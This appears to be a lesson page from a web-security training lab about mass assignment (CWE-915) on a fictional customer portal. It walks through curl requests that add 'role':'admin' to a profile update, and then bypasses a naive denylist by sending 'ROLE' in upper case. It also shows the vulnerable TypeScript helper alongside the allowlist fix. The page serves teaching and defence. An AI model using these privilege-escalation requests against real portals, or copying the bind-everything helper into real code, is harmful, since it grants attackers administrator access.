---
id: mass-assignment
category: A01
vulnerability: Mass assignment
title: A role in a profile update
target: portal
entry: login
modes: vulnerable, naive, fixed
order: 70
cwe: CWE-915
severity: 5
severity_reason: A customer makes themselves an admin of the portal
guide-1-field: customer
guide-2-field: secret
guide-2-submit: default
guide-6-field: customer
guide-7-field: secret
guide-7-submit: default
guide-11-field: customer
guide-12-field: secret
guide-12-submit: default
guide-16-field: customer
guide-17-field: secret
guide-17-submit: default
guide-1-why: Anna is an ordinary customer. She signs in with her own account.
guide-2-why: She lands on My invoices: a customer. Account would save her name, email and city.
guide-3-why: The attacker box signs in as Anna too and keeps her session cookie in `~/vulnerable.jar`, so curl can call the profile API as her.
guide-4-why: The update the Save button sends, with one more key. The helper writes every key to the column of that name: `role` is a column of `customers`, so Anna's row now says `admin`.
guide-5-why: The portal reads the role when someone signs in, so Anna signs in again in the Victim pane to pick it up.
guide-6-why: Anna's own username, as before.
guide-7-why: Her own password. The sign-in reads `admin` from her row and sends her to the back office, with every customer's email and the admin badge on her own name.
guide-8-why: Naive's sessions are their own: the attacker box signs in as Anna again, with the naive part's jar.
guide-9-why: The naive fix refuses a body with a `role` key: "You can't change your role."
guide-10-why: The same key in upper case. The check compares strings exactly and lets `ROLE` by; Postgres folds unquoted names to lower case, so `ROLE` is the column `role`.
guide-11-why: The Victim pane is on Naive's sign-in page. Anna signs in to pick up the role.
guide-12-why: The back office again: the denylist missed a spelling.
guide-13-why: Fixed's own sign-in for the attacker box, as Anna.
guide-14-why: Fixed copies only `full_name`, `email` and `city` and refuses any other key: "Unexpected field: role."
guide-15-why: The upper-case spelling is just another unexpected field: "Unexpected field: ROLE."
guide-16-why: Anna signs in on Fixed to check her role.
guide-17-why: My invoices: she is still a customer. Neither update reached the database.
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html
source: portal/src/variants/mass-assignment
guide-4-highlight: {"ok":true}
guide-7-highlight: Welcome back, anna.berg
summary-vulnerability: `PATCH api/profile` writes every key of the JSON body as a column of the customer's row, `role` included.
summary-exploit: Anna adds `"role":"admin"` to her profile update; at her next sign-in she lands in the back office, with every customer's email.
summary-fix: An allowlist: only `full_name`, `email` and `city` are accepted, any other key is a 400, and one constant `UPDATE` is keyed on the session's id.
---

## What

The Nordvik portal has a new **Account** page. A customer edits her name, email and city, and
**Save** sends them as JSON: `PATCH api/profile` with `{"full_name": …, "email": …, "city": …}`.

The handler doesn't pick those three fields out of the body. It hands the whole body to a small
generic helper that writes every key that looks like a column name to that column of `customers`.
The form only sends three keys, but the client decides what the body holds, and `customers` has a
column `role`. One extra key, `"role":"admin"`, and a customer is an administrator.

This is **mass assignment** (also called overposting or autobinding): the server binds every field a
request sends to the object it saves, including fields the user was never meant to set.

## Demo

**1. Vulnerable.** Sign in to the portal in the Victim pane as Anna. The customer name:

```victim
anna.berg
```

and the password:

```victim
midsommar-pole-7
```

She lands on **My invoices**: she is a customer. **Account** shows her profile; she can change her city
and press **Save** like any customer would. From the attacker box, sign in as Anna and keep her
session cookie,

```attacker-terminal
/opt/tools/portal-login.py mass-assignment/vulnerable anna.berg midsommar-pole-7
```

then send the profile update the Save button sends, with one more key:

```attacker-terminal
curl -s -b ~/vulnerable.jar -w '\n' -X PATCH http://portal:3000/v/mass-assignment/vulnerable/api/profile -H 'content-type: application/json' -d '{"city":"Lund","role":"admin"}'
```

`{"ok":true}`. The trace strip shows the statement the helper built,
`UPDATE customers SET city = $1, role = $2 WHERE id = $3`: Anna's row now says `admin`. The portal
reads the role when someone signs in, so sign in again as Anna in the Victim pane:

```victim-link
login
```

```victim
anna.berg
```

```victim
midsommar-pole-7
```

She lands in the **back office**, with every customer's email, and her own name in the list carries
the `admin` badge.

**2. Naive fix.** Reset the customer portal first: Anna is an admin now, and all three modes share
one database. Then switch to *Naive fix* (press `2`). Someone has added a check before the helper: a
body with a `role` key is refused. Sign in as Anna from the attacker box and send the same update:

```attacker-terminal
/opt/tools/portal-login.py mass-assignment/naive anna.berg midsommar-pole-7
```

```attacker-terminal
curl -s -b ~/naive.jar -w '\n' -X PATCH http://portal:3000/v/mass-assignment/naive/api/profile -H 'content-type: application/json' -d '{"city":"Lund","role":"admin"}'
```

`{"error":"You can't change your role."}`. Now spell the key in upper case:

```attacker-terminal
curl -s -b ~/naive.jar -w '\n' -X PATCH http://portal:3000/v/mass-assignment/naive/api/profile -H 'content-type: application/json' -d '{"city":"Lund","ROLE":"admin"}'
```

`{"ok":true}`. `ROLE` is not `role`, so the check lets it through, and the helper builds
`UPDATE customers SET city = $1, ROLE = $2 WHERE id = $3`. Postgres folds an unquoted identifier to
lower case, so `ROLE` is the column `role`. Sign in as Anna in the Victim pane:

```victim
anna.berg
```

```victim
midsommar-pole-7
```

The back office again.

**3. Fixed.** Reset the customer portal first (the bypass made Anna an admin), then switch to *Fixed*
(press `3`). Sign in as Anna from the attacker box and send both updates:

```attacker-terminal
/opt/tools/portal-login.py mass-assignment/fixed anna.berg midsommar-pole-7
```

```attacker-terminal
curl -s -b ~/fixed.jar -w '\n' -X PATCH http://portal:3000/v/mass-assignment/fixed/api/profile -H 'content-type: application/json' -d '{"city":"Lund","role":"admin"}'
```

```attacker-terminal
curl -s -b ~/fixed.jar -w '\n' -X PATCH http://portal:3000/v/mass-assignment/fixed/api/profile -H 'content-type: application/json' -d '{"city":"Lund","ROLE":"admin"}'
```

`{"error":"Unexpected field: role."}` and `{"error":"Unexpected field: ROLE."}`. Sign in as Anna in
the Victim pane:

```victim
anna.berg
```

```victim
midsommar-pole-7
```

**My invoices**: she is still a customer. The **Account** page still saves her name, email and city
in every mode.

Reset the customer portal to put the data back.

## Why

The vulnerable handler passes the request body straight to `updateColumns`, which turns every key
into a column of the `UPDATE`:

```ts
for (const [key, value] of Object.entries(fields)) {
  params.push(value);
  sets.push(`${key} = $${params.length}`);
}
```

The values are bound parameters, so this is not SQL injection: a regex keeps every key to letters,
digits and underscores,

```ts
const COLUMN = /^[A-Za-z_][A-Za-z0-9_]{0,31}$/;
```

so a key can name a column but never carry SQL, and only a real column of `customers` that the
portal may write gets through. But which
columns? Whichever the client names. The form decides nothing; `role` is as writable as `city`.

The naive fix adds a denylist of one:

```ts
if (Object.hasOwn(body, "role")) return { status: 400, error: "You can't change your role." };
```

The check compares JavaScript strings, exactly. The database doesn't: SQL identifiers that aren't
quoted are case-insensitive, and Postgres folds them to lower case, so `ROLE`, `Role` and `rOlE` all
name the column `role`. A denylist has to know every spelling of every dangerous field, and every
column someone adds next year (`is_staff`, `credit_limit`) is writable until someone remembers to
add it.

The portal reads the role at sign-in and keeps it in the session, so the new role counts from the
next sign-in: that delays the attack, it doesn't stop it.

## Fix

The fixed handler reads exactly the fields a customer may change, checks each one, and refuses
everything else:

```ts
const ALLOWED = new Set(["full_name", "email", "city"]);
const unexpected = Object.keys(body).find((k) => !ALLOWED.has(k));
if (unexpected !== undefined) return { status: 400, error: `Unexpected field: ${unexpected}.` };
```

It expects all three fields: an update that leaves out `full_name`, `email` or `city` is refused
too. Then it runs one constant statement keyed on the session's customer:

```ts
const UPDATE_SQL = "UPDATE customers SET full_name = $1, email = $2, city = $3 WHERE id = $4";
```

This is an **allowlist**, a DTO (data transfer object) for the profile update: the request is copied
into an object that has only the fields this operation accepts, and only that object is saved. The
role is not something a profile update can name, in any spelling. Refusing unknown fields (instead of
silently dropping them) also shows a client bug or a probe in the logs. A change of role belongs to
a separate operation that checks the caller is an administrator.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- Never bind a request body to a model wholesale. Copy the fields the operation allows, by name,
  into a DTO and save that.
- Allowlists, not denylists: a denylist misses other spellings (`ROLE`), aliases and every column
  added later.
- The database's idea of a name (case folding, quoting) is not your string compare's. Don't let
  client keys become identifiers at all.
- Privileged fields (role, owner, price, verified) change only in their own operation, with its own
  authorization check.
- Weakness: [CWE-915: Improperly Controlled Modification of Dynamically-Determined Object Attributes](https://cwe.mitre.org/data/definitions/915.html).
- Further reading: the [OWASP Mass Assignment Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html).
